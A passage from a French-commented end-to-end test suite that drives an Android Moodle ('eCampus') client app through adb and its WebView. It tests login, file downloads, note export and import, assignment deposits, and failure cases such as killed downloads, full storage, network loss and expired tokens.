      // Faux eCampus : choix de l'établissement, puis page du CAS (attendue avant de saisir).
      await l.tap('[...document.links].find(a=>/Versailles/.test(a.textContent))');
      check('établissement choisi, page du CAS affichée', await l.until('location.pathname.startsWith("/cas/") && document.readyState==="complete"').catch(() => false), 'pas de CAS');
      l.close();
      l = await loginPage(SITE);
    }
    check('formulaire de connexion affiché', await l.until('document.readyState==="complete" && document.querySelector("input[name=username]")'), 'absent');
    const typed = [await l.type('document.querySelector("input[name=username]")', ACCOUNT.MOODLE_USER),
      await l.type('document.querySelector("input[name=password]")', ACCOUNT.MOODLE_PASS)];
    check('identifiant et mot de passe saisis dans les champs', typed.every(Boolean), JSON.stringify(typed));
    check('identifiant et mot de passe tapés, formulaire envoyé', await l.tap('document.querySelector("#loginbtn") ?? document.querySelector("form button[type=submit]") ?? document.querySelector("form button")'), 'bouton absent');
    if (process.env.E2E_DEBUG) { await sleep(4000); console.log('       page après envoi :', await l.js('location.href + " " + (document.querySelector(".alert, .loginerrors, #loginerrormessage")?.innerText ?? document.body.innerText.slice(0, 400)).replace(/\\s+/g, " ")').catch(() => 'fermée')); }
    l.close();
    for (let i = 0; i < 30; i++) { await sleep(1000); o = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>({tok:o.setup.tokenSet,n:o.assignments.length,run:o.sync.running,err:o.sync.error}))').catch(() => null); if (o?.tok && o.n > 0 && !o.run) break; }
    check(`connecté et synchronisé (${JSON.stringify(o)})`, o?.tok === true && o.n > 0 && !o.err, JSON.stringify(o));
    const rows = await p.js('document.querySelectorAll(".item").length');
    check(`liste des devoirs affichée (${rows} lignes)`, rows > 0, rows);
    p.close();
  },
  // network, fileExists, download, openFile, deleteFile : fichier de cours touché, ouvert, puis supprimé des Réglages.
  async fichiersui() {
    console.log('== Interface : fichier de cours touché, téléchargé, ouvert, puis supprimé');
    let p = await launch(); await settled(p);
    await p.js('fetch("/api/files",{method:"DELETE"})');
    check('onglet « Cours » touché', await p.tap('[...document.querySelectorAll(".tabbar .tab")].find(b=>/Cours/.test(b.textContent))'), 'absent');
    await sleep(1200);
    check('premier cours touché', await p.tap(sel('.pane-list button.item')), 'absent');
    await sleep(1500);
    const fileLink = sel('.pane-detail a.file[href^="/api/file?"]');
    await p.until(fileLink, 20000);
    const name = await p.js(`(${fileLink})?.textContent.trim().split(/\s/)[0] ?? ""`);
    check(`fichier « ${name} » touché`, await p.tap(fileLink), 'absent');
    let top = '';
    for (const t0 = Date.now(); Date.now() - t0 < 30000 && !/Chooser|Resolver|intentresolver/i.test(top);) { await sleep(700); top = topActivity(); }
    // En cas d'échec : message de l'appli, puis ouvertures d'écran demandées à Android (l'appli n'a rien demandé, ou Android n'a rien montré).
    if (!/Chooser|Resolver|intentresolver/i.test(top)) {
      console.log(`       message : « ${await p.js('document.querySelector(".toast.on")?.textContent ?? ""')} »`);
      console.log(tryAdb('logcat', '-d', '-s', 'ActivityTaskManager:I').split('\n').filter((x) => /START u0/.test(x)).slice(-4).map((x) => `       ${x.trim()}`).join('\n'));
    }
    check(`fichier téléchargé puis proposé aux applis du téléphone (${top.trim().split(' ').slice(-2).join(' ')})`, /Chooser|Resolver|intentresolver/i.test(top), top.trim());
    if (/Chooser|Resolver|intentresolver/i.test(top)) adb('shell', 'input', 'keyevent', 'KEYCODE_BACK');
    await sleep(1500);
    p.close(); p = await page();
    const usage = await p.js('fetch("/api/files/usage").then(r=>r.json())');
    const onDisk = () => adb('shell', `run-as ${PKG} sh -c 'find files/fichiers -type f 2>/dev/null | wc -l'`).trim();
    const ls = onDisk();
    check(`copie hors ligne présente (${JSON.stringify(usage)}, ${ls} fichier sur le disque)`, usage.count === 1 && ls === '1', `${JSON.stringify(usage)} ${ls}`);
    // Le détail d'un cours n'a que « Retour » : on revient à la liste, qui porte l'icône des Réglages.
    await p.tap(sel('.pane-detail button[aria-label="Retour"]')); await sleep(1000);
    check('Réglages ouverts', await openSettings(p), 'feuille fermée');
    await sleep(1000);
    // Le bouton s'active une fois l'espace utilisé relu.
    await p.until(button('/^Tout supprimer$/'), 8000);
    check('« Tout supprimer » touché', await p.tap(button('/^Tout supprimer$/')), 'absent');
    await sleep(1500);
    const ls2 = onDisk();
    check(`fichier effacé du disque (${ls2})`, ls2 === '0', ls2);
    p.close();
  },
  // ws, setReminders, notifyNow, background, saveDocument, openDocument, get : gestes des Réglages et d'un devoir.
  async reglagesui() {
    console.log('== Interface : actualiser, synchro appli fermée, notes exportées puis importées, emploi du temps');
    tryAdb('shell', 'pm', 'grant', PKG, 'android.permission.POST_NOTIFICATIONS');
    let p = await launch(); await settled(p);
    const ids = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>o.assignments.filter(a=>a.state!=="rendu").map(a=>a.id))');
    const id = ids[0];
    // Note perso tapée sur un devoir.
    await openAssignment(p, id);
    const note = `Note e2e ${Date.now()}`;
    await p.js(`(()=>{const t=document.querySelector('[aria-label="Notes personnelles (markdown)"]'); t.value=""; t.dispatchEvent(new Event("input",{bubbles:true}))})()`);
    await p.until(sel('[aria-label="Notes personnelles (markdown)"]'), 20000);
    check('note tapée dans le devoir', await p.type(sel('[aria-label="Notes personnelles (markdown)"]'), note), 'champ absent');
    await sleep(1500);
    const saved = await p.js(`fetch("/api/notes/export").then(r=>r.json()).then(d=>d.notes.some(n=>n.body===${JSON.stringify(note)}))`);
    check('note enregistrée', saved === true, String(saved));
    // Nouveautés et rappels à l'actualisation.
    await fetch(`${MOCK}/__newassign`).catch(() => {});
    const count = () => adb('shell', 'dumpsys', 'notification', '--noredact').split('android.title=String (Nouveau devoir)').length - 1;
    const c0 = count(), calls0 = (await (await fetch(`${MOCK}/__stats`)).json()).calls;
    await p.js('location.hash="#/"'); await sleep(800);
    check('Réglages ouverts', await openSettings(p), 'feuille fermée');
    await sleep(800);
    // « Actualiser » est désactivé pendant une synchro : on attend qu'il redevienne actif.
    await settled(p); await p.until(button('/^Actualiser$/'), 60000);
    check('« Actualiser » touché', await p.tap(button('/^Actualiser$/')), 'absent');
    await settled(p);
    let c1 = c0; for (let i = 0; i < 20 && c1 === c0; i++) { await sleep(1000); c1 = count(); }
    const calls1 = (await (await fetch(`${MOCK}/__stats`)).json()).calls;
    check(`synchro par le bouton (${calls1 - calls0} appels web service)`, calls1 > calls0, `${calls0} -> ${calls1}`);
    check(`alerte « Nouveau devoir » affichée (${c0} -> ${c1})`, c1 > c0, `${c0} -> ${c1}`);
    check(`rappels programmés en alarmes Android (${alarms()})`, alarms() > 0, String(alarms()));
    // Synchro appli fermée : 1 h, relu par le natif, puis 3 h.
    check('« 1 h » touché (synchro appli fermée)', await p.tap('[...document.querySelectorAll("[aria-label=\\"Synchro appli fermée\\"] button")].find(b=>b.textContent.trim()==="1 h")'), 'absent');
    await sleep(800);
    const bg = await p.js('Capacitor.Plugins.Ecampus.background({}).then(r=>r.hours)');
    check(`réglage relu par le natif (${bg} h)`, bg === 1, String(bg));
    await p.tap('[...document.querySelectorAll("[aria-label=\\"Synchro appli fermée\\"] button")].find(b=>b.textContent.trim()==="3 h")');
    // Export des notes : dialogue « Enregistrer » d'Android.
    adb('shell', 'rm -f /sdcard/Download/notes-ecampus-*.json');
    check('« Exporter » touché', await p.tap(button('/^Exporter$/')), 'absent');
    const save = await waitUi((n) => n.pkg.includes('documentsui') && /^(save|enregistrer)$/i.test(n.text));
    if (save) tapAt(save);
    let exported = '';
    for (let i = 0; i < 15 && !exported; i++) { await sleep(700); exported = adb('shell', 'ls /sdcard/Download/notes-ecampus-*.json 2>/dev/null || true').trim(); }
    check(`notes exportées dans Téléchargements (${exported.split('/').pop()})`, !!save && !!exported, save ? 'fichier absent' : 'bouton Save absent');
    // Import du fichier exporté : relu par le natif, appliqué par le cœur (la note du téléphone, identique, est gardée).
    check('« Importer » touché', await p.tap(button('/^Importer$/')), 'absent');
    const err = await pickInDocumentsUI([exported.split('/').pop()]);
    check('fichier exporté choisi dans le sélecteur', !err, err);
    let toastImp = '';
    for (let i = 0; i < 15 && !toastImp; i++) { await sleep(500); toastImp = await p.js('document.querySelector(".toast.on")?.textContent ?? ""'); }
    // Notes du fichier toutes déjà présentes à l'identique (d'autres cas peuvent en avoir laissé) : rien d'ajouté ni de remplacé.
    check(`import lu et appliqué (« ${toastImp} »)`, /^Import : 0 ajoutée, 0 remplacée, [1-9]\d* gardée/.test(toastImp), toastImp);
    // Emploi du temps : lien collé dans la feuille, téléchargé par le natif (get).
    check('« Ajouter » ou « Modifier » (emploi du temps) touché', await p.tap('[...document.querySelectorAll(".setrow")].find(r=>/Emploi du temps/.test(r.textContent))?.querySelector("button")'), 'absent');
    await sleep(800);
    await p.js('(()=>{const f=document.querySelector("dialog.sheet[open] .tokenfield"); f.value=""; f.dispatchEvent(new Event("input",{bubbles:true}))})()');
    await p.type(sel('dialog.sheet[open] .tokenfield'), `${SITE}/cal/ical/G1-FICTIF/schedule.ics`);
    check('lien enregistré', await p.tap(button('/^(Enregistrer|Remplacer le lien)$/')), 'absent');
    let ev = null;
    for (let i = 0; i < 20; i++) {
      await sleep(700);
      ev = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>({n:o.setup.icalEvents,err:o.setup.icalError,shown:document.querySelector("dialog.sheet[open] .banner.err")?.textContent ?? null}))');
      if (ev.n > 0 || ev.shown) break;
    }
    check(`séances lues depuis le lien (${JSON.stringify(ev)})`, ev?.n > 0 && !ev.err, JSON.stringify(ev));
    p.close();
  },
  // openExternal : « Ouvrir sur eCampus » d'un devoir (appli Moodle absente : repli sur le site dans le navigateur).
  async lienui() {
    console.log('== Interface : « Ouvrir sur eCampus »');
    let p = await launch(); await settled(p);
    const id = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>o.assignments[0].id)');
    await openAssignment(p, id);
    check('« Ouvrir sur eCampus » touché', await p.tap(sel('.detail a[aria-label="Ouvrir sur eCampus"]')), 'absent');
    let top = '';
    for (let i = 0; i < 15 && (!top || top.includes(PKG)); i++) { await sleep(700); top = topActivity(); }
    check(`page du devoir ouverte hors de l'appli (${top.trim().split(' ').slice(-2).join(' ')})`, !!top && !top.includes(PKG), top.trim());
    adb('shell', 'input', 'keyevent', 'KEYCODE_BACK');
    p.close();
  },
  // Contre le Moodle de test (APK .moodle, E2E_SITE et E2E_ENV ; Moodle remis à zéro par moodle-reset.sh juste avant) :
  // devoirs réels de chaque type, tout par l'interface. Le résultat lu à l'écran est celui que l'appli relit sur Moodle.
  async moodle() {
    console.log('== Moodle de test : dépôts par l\'interface sur chaque type de devoir');
    const long = `${'compte-rendu-de-travaux-pratiques-'.repeat(7)}final.pdf`;
    pushDownloads({ "Capture d'écran.png": 'image png', 'été.pdf': 'premier fichier été', 'cours 📚 #1.pdf': 'emoji', [long]: 'nom long', 'ajout.pdf': 'ajout', 'photo.pdf': 'pas une image', 'b.pdf': 'b' });
    const p = await launch(); await settled(p);
    const ids = await p.js('fetch("/api/overview").then(r=>r.json()).then(o=>Object.fromEntries(o.assignments.map(a=>[a.name,a.id])))');
    check(`devoirs du Moodle de test lus (${Object.keys(ids).length})`, Object.keys(ids).length >= 8, JSON.stringify(ids));

    await openAssignment(p, ids['Fichiers seulement']);
    // Trois tours : la capture (image, choisie dans Téléchargements), puis les noms piégés (fichiers gardés retéléchargés
    // depuis Moodle), puis un ajout (quatre fichiers gardés, emoji et « # » compris, retéléchargés).
    let r = await uiDeposit(p, ["Capture d'écran.png"]);
    check(`apostrophe : reçu par Moodle sous le nom annoncé (« ${(r.result ?? r.error ?? '').replace(/\s+/g, ' ').slice(0, 120)} »)`, /bien reçu/.test(r.result ?? '') && /Capture décran\.png/.test(r.result), JSON.stringify(r).slice(0, 400));
    // Le nom à emoji : uiautomator ne relève pas toujours les emoji dans le sélecteur ; ce fichier est posé dans l'appli
    // comme le ferait le sélecteur, et l'envoi (en-tête multipart, retéléchargement ensuite) passe par le code natif.
    const fid = ids['Fichiers seulement'];
    adb('shell', `run-as ${PKG} sh -c "mkdir -p files/depots/${fid} && printf emoji > files/depots/${fid}/emoji-e2e"`);
    await p.js(`fetch("/api/assignments/${fid}/deposit/files",{method:"POST",body:JSON.stringify({files:[{path:"depots/${fid}/emoji-e2e",name:"cours 📚 #1.pdf",size:5}]})})`);
    await openAssignment(p, fid);
    r = await uiDeposit(p, ['été.pdf', long]);
    check(`emoji, « # », accents, nom de 247 caractères reçus, fichier gardé renvoyé (« ${(r.result ?? r.error ?? '').replace(/\s+/g, ' ').slice(0, 120)} »)`, /bien reçu ton dépôt \(4 fichiers\)/.test(r.result ?? '') && /cours 📚 #1\.pdf/.test(r.result), JSON.stringify(r).slice(0, 400));
    r = await uiDeposit(p, ['ajout.pdf']);
    check(`quatre fichiers gardés retéléchargés depuis Moodle puis renvoyés (« ${(r.result ?? r.error ?? '').replace(/\s+/g, ' ').slice(0, 120)} »)`, /bien reçu ton dépôt \(5 fichiers\)/.test(r.result ?? ''), JSON.stringify(r).slice(0, 400));

    await openAssignment(p, ids['Images seulement']);
    r = await uiDeposit(p, ['photo.pdf'], { confirm: false });
    check(`« image » : PDF refusé dans la feuille (${r.problems?.join(' ')})`, r.problems?.some((x) => /type refusé/.test(x)), JSON.stringify(r).slice(0, 300));
    await p.js('document.querySelector("dialog.sheet[open]")?.close()'); await sleep(500);
    await p.tap(sel('button[aria-label="Retirer photo.pdf"]')); await sleep(1000);
    r = await uiDeposit(p, ["Capture d'écran.png"]);
    check('« image » : capture .png reçue', /bien reçu/.test(r.result ?? ''), JSON.stringify(r).slice(0, 300));

    await openAssignment(p, ids['Un fichier maximum']);
    r = await uiDeposit(p, ['été.pdf', 'b.pdf'], { confirm: false });
    check(`un fichier maximum : refus dans la feuille (${r.problems?.join(' ')})`, r.problems?.some((x) => /maximum/.test(x)), JSON.stringify(r).slice(0, 300));
    await p.js('document.querySelector("dialog.sheet[open]")?.close()'); await sleep(500);
    await p.tap(button('/^Annuler la préparation$/')); await sleep(1000);

    await openAssignment(p, ids['Date limite passée']);
    const closed = await p.js('({txt: document.querySelector(".deposit")?.innerText ?? "", add: !!' + button('/^Ajouter des fichiers$/') + '})');
    check('date limite passée : dépôt fermé, aucun bouton d\'ajout', /fermé sur eCampus/.test(closed.txt) && !closed.add, JSON.stringify(closed).slice(0, 200));

    await openAssignment(p, ids['Déclaration obligatoire']);
    r = await uiDeposit(p, ['été.pdf']);
    check(`brouillon enregistré sur Moodle (« ${(r.result ?? r.error ?? '').replace(/\s+/g, ' ').slice(0, 100)} »)`, /bien reçu/.test(r.result ?? ''), JSON.stringify(r).slice(0, 300));
    await sleep(1500);
    const blocked = await p.js('[...document.querySelectorAll("button")].find(b=>/Soumettre pour évaluation/.test(b.textContent))?.disabled');
    check('« Soumettre pour évaluation » bloqué tant que la déclaration n\'est pas cochée', blocked === true, String(blocked));
    check('déclaration cochée', await p.tap(sel('.deposit input[type=checkbox]')), 'case absente');
    await sleep(500);
    check('« Soumettre pour évaluation » touché', await p.tap(button('/^Soumettre pour évaluation$/')), 'absent');
    let st = '';
    for (let i = 0; i < 30 && st !== 'rendu'; i++) { await sleep(1000); st = await p.js(`fetch("/api/overview").then(r=>r.json()).then(o=>o.assignments.find(a=>a.id===${ids['Déclaration obligatoire']})?.state)`); }
    check(`soumis pour évaluation sur Moodle (état « ${st} »)`, st === 'rendu', st);
    p.close();
  },
  // Rappels effacés par un arrêt forcé (réglage Android, gestionnaire de batterie) : l'ouverture de l'appli, même sans
  // réseau, doit les reprogrammer.
  async rearm() {
    console.log('== Rappels reprogrammés à l\'ouverture après un arrêt forcé, sans réseau');
    tryAdb('shell', 'pm', 'grant', PKG, 'android.permission.POST_NOTIFICATIONS');
    let p = await launch(); await settled(p);
    // Les alarmes se posent une à une : on attend que leur nombre ne bouge plus.
    let n0 = -1;
    for (let i = 0; i < 20 && (n0 !== alarms() || n0 === 0); i++) { n0 = alarms(); await sleep(2000); }
    p.close();
    adb('shell', 'am', 'force-stop', PKG);
    check(`arrêt forcé : alarmes effacées par Android (${n0} -> ${alarms()})`, n0 > 0 && alarms() === 0, `${n0} -> ${alarms()}`);
    airplane(true); await sleep(3000);
    try {
      adb('shell', 'am', 'start', '-W', '-n', `${PKG}/io.github.sphyserx.ecampus.MainActivity`);
      let n1 = 0;
      for (let i = 0; i < 15 && n1 < n0; i++) { await sleep(1000); n1 = alarms(); }
      check(`appli rouverte sans réseau : rappels reprogrammés (${n1} / ${n0})`, n1 === n0, `${n1} / ${n0}`);
    } finally { airplane(false); await sleep(5000); }
  },
  // ---- Cas de vie réelle (faux eCampus), par l'interface. Devoirs « Devoir N.0 » et « N.1 » : sans groupe, donc les miens
  // (« N.2 » vise le groupe A2, pas celui de l'étudiant fictif).
  // Appli tuée pendant le téléchargement d'un gros fichier de cours : rien de marqué hors ligne, pas de reste sur le disque,
  // et le fichier se télécharge entier au toucher suivant.
  async tuedl() {
    console.log('== Appli tuée pendant un téléchargement');
    await fetch(`${MOCK}/__bigfile?kb=8192&kbps=400`);
    const parts = () => adb('shell', `run-as ${PKG} sh -c 'find files/fichiers -name "*.part" 2>/dev/null | wc -l'`).trim();
    try {
      let p = await launch(); await settled(p);
      await p.js('fetch("/api/files",{method:"DELETE"})');
      await p.tap('[...document.querySelectorAll(".tabbar .tab")].find(b=>/Cours/.test(b.textContent))'); await sleep(1200);
      await p.tap(sel('.pane-list button.item'));
      await p.until(sel('.pane-detail a.file[href^="/api/file?"]'), 20000);
      check('fichier de 8 Mo touché', await p.tap(sel('.pane-detail a.file[href^="/api/file?"]')), 'absent');
      let part = '0';
      for (let i = 0; i < 20 && part === '0'; i++) { await sleep(500); part = parts(); }
      check(`téléchargement en cours (${part} fichier .part)`, part !== '0', part);
      // Copie orpheline (appli tuée entre la copie et son enregistrement) à côté d'un dépôt préparé, qui doit rester.
      await p.js('fetch("/api/assignments/1062/deposit",{method:"DELETE"})');
      adb('shell', `run-as ${PKG} sh -c "mkdir -p files/depots/1062 && printf orphelin > files/depots/1062/orpheline && printf garde > files/depots/1062/garde"`);
      await p.js('fetch("/api/assignments/1062/deposit/files",{method:"POST",body:JSON.stringify({files:[{path:"depots/1062/garde",name:"garde.pdf",size:5}]})})');
      p.close();
      adb('shell', 'am', 'force-stop', PKG);
      p = await launch(5000);
      const depots = adb('shell', `run-as ${PKG} sh -c 'ls files/depots/1062'`).trim().split(/\s+/).sort().join(',');
      check(`copie orpheline effacée, dépôt préparé gardé (${depots})`, depots === 'garde', depots);
      await p.js('fetch("/api/assignments/1062/deposit",{method:"DELETE"})');
      const u = await p.js('fetch("/api/files/usage").then(r=>r.json())');
      check(`après l'arrêt : rien de marqué hors ligne (${JSON.stringify(u)})`, u.count === 0, JSON.stringify(u));
      const left = parts();
      check(`après l'arrêt et la réouverture : pas de morceau laissé sur le disque (${left})`, left === '0', left);
      await fetch(`${MOCK}/__bigfile?kb=8192&kbps=20000`);
      await p.tap('[...document.querySelectorAll(".tabbar .tab")].find(b=>/Cours/.test(b.textContent))'); await sleep(1200);
      await p.tap(sel('.pane-list button.item'));
      await p.until(sel('.pane-detail a.file[href^="/api/file?"]'), 20000);
      await p.tap(sel('.pane-detail a.file[href^="/api/file?"]'));
      let u2 = null;
      for (let i = 0; i < 40 && !(u2?.count === 1); i++) { await sleep(1000); u2 = await p.js('fetch("/api/files/usage").then(r=>r.json())').catch(() => null); }
      check(`nouvel essai : fichier entier (${JSON.stringify(u2)})`, u2?.count === 1 && u2.bytes === 8192 * 1024, JSON.stringify(u2));
      adb('shell', 'input', 'keyevent', 'KEYCODE_BACK');
      p.close();
    } finally { await fetch(`${MOCK}/__bigfile?kb=0`); }
  },
  // Stockage presque plein : un fichier trop gros pour la place restante est refusé proprement, sans copie partielle.
  async plein() {
    console.log('== Stockage presque plein');
    const id = 1060;
    pushDownloads({ 'gros-60Mo.pdf': 'x'.repeat(60 * 1024 * 1024) });
    const free = () => Number(adb('shell', 'df -k /data | tail -1').trim().split(/\s+/)[3]);
    // 40 Mo laissés libres : de quoi faire tourner Android et uiautomator, pas de quoi copier 60 Mo.
    const fill = Math.max(0, free() - 40 * 1024);
    adb('shell', `dd if=/dev/zero of=/data/local/tmp/plein bs=1048576 count=${Math.floor(fill / 1024)} 2>/dev/null; true`);
    try {
      // Android garde quelques Mo de marge selon l'image : seul compte que le fichier de 60 Mo ne tienne plus.
      check(`stockage rempli (${free()} Ko libres, moins que le fichier de 60 Mo)`, free() < 60 * 1024, String(free()));
      const p = await launch(); await settled(p);
      await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
      await openAssignment(p, id);
      check('« Ajouter des fichiers » touché', await p.tap(button('/^Ajouter des fichiers$/')), 'absent');
      const err = await pickInDocumentsUI(['gros-60Mo.pdf']);
      check('fichier de 60 Mo choisi', !err, err);
      let shown = '';
      for (let i = 0; i < 30 && !shown; i++) { await sleep(500); shown = await p.js('document.querySelector(".deposit .problem")?.textContent ?? ""'); }
      check(`refus affiché (« ${shown} »)`, /Copie du fichier impossible/.test(shown), shown);
      const left = adb('shell', `run-as ${PKG} sh -c 'ls files/depots/${id} 2>/dev/null | wc -l'`).trim();
      check(`aucune copie partielle laissée (${left} fichier dans depots/${id})`, left === '0', left);
      const appAlive = adb('shell', 'pidof', PKG).trim();
      check('appli toujours en marche', !!appAlive, 'arrêtée');
      p.close();
    } finally { adb('shell', 'rm -f /data/local/tmp/plein /sdcard/Download/gros-60Mo.pdf'); }
  },
  // Téléphone sans sélecteur de fichiers (appli « Fichiers » désactivée, système allégé) : message, pas de plantage.
  async sansselecteur() {
    console.log('== Pas de sélecteur de fichiers Android');
    const id = 1060;
    // Nom du sélecteur selon l'image : Google (Android 10 et plus) ou AOSP (Android 8 et 9).
    const installed = tryAdb('shell', 'pm', 'list', 'packages', 'documentsui');
    const ui = ['com.google.android.documentsui', 'com.android.documentsui'].find((x) => installed.includes(`package:${x}\n`) || installed.trim().endsWith(`package:${x}`));
    const had = !!ui;
    if (had) tryAdb('shell', 'pm', 'disable-user', '--user', '0', ui);
    try {
      const p = await launch(); await settled(p);
      await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
      await openAssignment(p, id);
      check('« Ajouter des fichiers » touché', await p.tap(button('/^Ajouter des fichiers$/')), 'absent');
      await sleep(2000);
      const alive = !!tryAdb('shell', 'pidof', PKG).trim();
      check('appli toujours en marche', alive, 'arrêtée');
      if (!alive) return;
      let shown = '';
      for (let i = 0; i < 20 && !shown; i++) { await sleep(500); shown = await p.js('document.querySelector(".deposit .problem")?.textContent ?? ""'); }
      check(`message affiché (« ${shown} »)`, /sélecteur de fichiers/.test(shown), shown);
      p.close();
    } finally { if (had) tryAdb('shell', 'pm', 'enable', ui); }
  },
  // Réseau coupé au milieu d'un envoi : échec expliqué, dépôt préparé gardé, rien d'enregistré ; renvoi possible ensuite.
  async coupure() {
    console.log('== Réseau coupé pendant un envoi');
    const id = 1060;
    pushDownloads({ 'rapport-4Mo.pdf': 'r'.repeat(4 * 1024 * 1024) });
    const p = await launch(); await settled(p);
    await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
    await openAssignment(p, id);
    await fetch(`${MOCK}/__slowupload?kbps=200`);
    const before = (await (await fetch(`${MOCK}/__saved`)).json()).length;
    let r;
    try {
      check('« Ajouter des fichiers » touché', await p.tap(button('/^Ajouter des fichiers$/')), 'absent');
      check('fichier de 4 Mo choisi', !(await pickInDocumentsUI(['rapport-4Mo.pdf'])), 'absent');
      await p.until(button('/^Envoyer$/'), 20000);
      const sent = uiDeposit(p, []);
      await sleep(6000);
      airplane(true);
      r = await sent;
    } finally { airplane(false); await fetch(`${MOCK}/__slowupload?kbps=0`); }
    check(`échec expliqué (« ${(r?.result ?? '').slice(0, 140)} »)`, /réseau/.test(r?.result ?? '') && /conservé/.test(r.result), JSON.stringify(r).slice(0, 300));
    const after = (await (await fetch(`${MOCK}/__saved`)).json()).length;
    check(`rien d'enregistré sur eCampus (${before} -> ${after})`, after === before, `${before} -> ${after}`);
    const dep = await p.js(`fetch("/api/assignments/${id}/deposit").then(r=>r.json())`);
    check('dépôt préparé gardé sur le téléphone', dep.pending?.files.length === 1, JSON.stringify(dep).slice(0, 200));
    await sleep(5000);
    await p.js('document.querySelector(".okbox")?.remove()');
    r = await uiDeposit(p, []);
    check(`renvoi réussi une fois le réseau revenu (« ${(r.result ?? r.error ?? '').slice(0, 80)} »)`, /bien reçu/.test(r.result ?? ''), JSON.stringify(r).slice(0, 300));
    p.close();
  },
  // Jeton expiré pendant un dépôt : avant la feuille (relecture d'eCampus) et après (envoi), message clair, rien de perdu.
  async jetondepot() {
    console.log('== Jeton expiré pendant un dépôt');
    const id = 1050;
    pushDownloads({ 'tp-jeton.pdf': 'tp' });
    const p = await launch(); await settled(p);
    await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
    await openAssignment(p, id);
    try {
      check('« Ajouter des fichiers » touché', await p.tap(button('/^Ajouter des fichiers$/')), 'absent');
      check('fichier choisi', !(await pickInDocumentsUI(['tp-jeton.pdf'])), 'absent');
      await p.until(button('/^Envoyer$/'), 20000);
      await fetch(`${MOCK}/__rotate`);
      await p.tap(button('/^Envoyer$/'));
      let shown = '';
      for (let i = 0; i < 20 && !shown; i++) { await sleep(500); shown = await p.js('document.querySelector(".deposit .problem")?.textContent ?? ""'); }
      check(`jeton expiré avant l'envoi : « ${shown} »`, /session eCampus a expiré.*reconnecte-toi/.test(shown) && /conservé/.test(shown), shown);
      await fetch(`${MOCK}/__rotate?to=0123456789abcdef0123456789abcdef`);
      const r1 = uiDeposit(p, [], { confirm: false });
      await r1;
      await fetch(`${MOCK}/__rotate`);
      await p.tap(button('/^Confirmer le dépôt$/'));
      let msg = '';
      for (let i = 0; i < 40 && !msg; i++) { await sleep(500); msg = await p.js('document.querySelector(".deposit .problem")?.textContent ?? ""'); }
      check(`jeton expiré pendant l'envoi : « ${msg} »`, /session eCampus a expiré/.test(msg) && /conservé/.test(msg), msg);
      const dep = await p.js(`fetch("/api/assignments/${id}/deposit").then(r=>r.json())`);
      check('dépôt préparé gardé', dep.pending?.files.length === 1, JSON.stringify(dep).slice(0, 200));
    } finally { await fetch(`${MOCK}/__rotate?to=0123456789abcdef0123456789abcdef`); }
    await sleep(1000);
    const r = await uiDeposit(p, []);
    check(`envoi réussi une fois reconnecté (« ${(r.result ?? r.error ?? '').slice(0, 80)} »)`, /bien reçu/.test(r.result ?? ''), JSON.stringify(r).slice(0, 300));
    p.close();
  },
  // Deux dépôts préparés en même temps : envoyer l'un ne touche pas à l'autre.
  async deuxdepots() {
    console.log('== Deux dépôts préparés en même temps');
    const [a, b] = [1041, 1040];
    pushDownloads({ 'premier.pdf': 'premier dépôt', 'second.pdf': 'second dépôt, différent' });
    const p = await launch(); await settled(p);
    for (const [id, f] of [[a, 'premier.pdf'], [b, 'second.pdf']]) {
      await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
      await openAssignment(p, id);
      await p.tap(button('/^Ajouter des fichiers$/'));
      check(`« ${f} » préparé sur le devoir ${id}`, !(await pickInDocumentsUI([f])) && await p.until(button('/^Envoyer$/'), 20000), 'échec');
    }
    await openAssignment(p, a);
    const r = await uiDeposit(p, []);
    check('premier dépôt envoyé', /bien reçu/.test(r.result ?? ''), JSON.stringify(r).slice(0, 200));
    const other = await p.js(`fetch("/api/assignments/${b}/deposit").then(r=>r.json())`);
    check('second dépôt intact (préparé, son fichier)', other.pending?.files.map((f) => f.name).join() === 'second.pdf', JSON.stringify(other).slice(0, 200));
    await openAssignment(p, b);
    const r2 = await uiDeposit(p, []);
    const saved = (await (await fetch(`${MOCK}/__saved`)).json()).filter((x) => x.assign === b).at(-1);
    check(`second dépôt envoyé avec son propre fichier (${JSON.stringify(saved?.files)})`, /bien reçu/.test(r2.result ?? '') && saved?.files[0]?.size === Buffer.byteLength('second dépôt, différent'), JSON.stringify(r2).slice(0, 200));
    p.close();
  },
  // Très gros fichier (120 Mo) : copié en flux sans faire tomber l'appli, refusé avant l'envoi s'il dépasse la limite.
  async grosfichier() {
    console.log('== Très gros fichier (120 Mo)');
    const id = 1051;
    const dir = `${process.env.TMPDIR || '/tmp'}/e2e-gros-${process.pid}`;
    mkdirSync(dir, { recursive: true });
    execFileSync('dd', ['if=/dev/zero', `of=${dir}/gros-120Mo.zip`, 'bs=1048576', 'count=120'], { stdio: 'ignore' });
    execFileSync('adb', ['-s', S, 'push', `${dir}/gros-120Mo.zip`, '/sdcard/Download/'], { stdio: 'ignore' });
    rmSync(dir, { recursive: true, force: true });
    scanDownloads(['gros-120Mo.zip']);
    try {
      const p = await launch(); await settled(p);
      await p.js(`fetch("/api/assignments/${id}/deposit",{method:"DELETE"})`);
      await openAssignment(p, id);
      const pid = adb('shell', 'pidof', PKG).trim();
      await p.tap(button('/^Ajouter des fichiers$/'));
      check('fichier de 120 Mo choisi', !(await pickInDocumentsUI(['gros-120Mo.zip'])), 'absent');
      const ok = await p.until(button('/^Envoyer$/'), 90000);
      const dep = await p.js(`fetch("/api/assignments/${id}/deposit").then(r=>r.json())`);
      check(`copié en entier dans l'appli (${dep.pending?.files[0]?.size} octets), même processus`, ok && dep.pending?.files[0]?.size === 120 * 1048576 && adb('shell', 'pidof', PKG).trim() === pid, JSON.stringify(dep).slice(0, 200));
      const r = await uiDeposit(p, [], { confirm: false });
      check(`refusé avant l'envoi : limite de 10 Mo (${r.problems?.join(' ')})`, r.problems?.some((x) => /taille maximale/.test(x)), JSON.stringify(r).slice(0, 300));
      await p.js('document.querySelector("dialog.sheet[open]")?.close()'); await sleep(500);
      await p.tap(button('/^Annuler la préparation$/')); await sleep(1000);
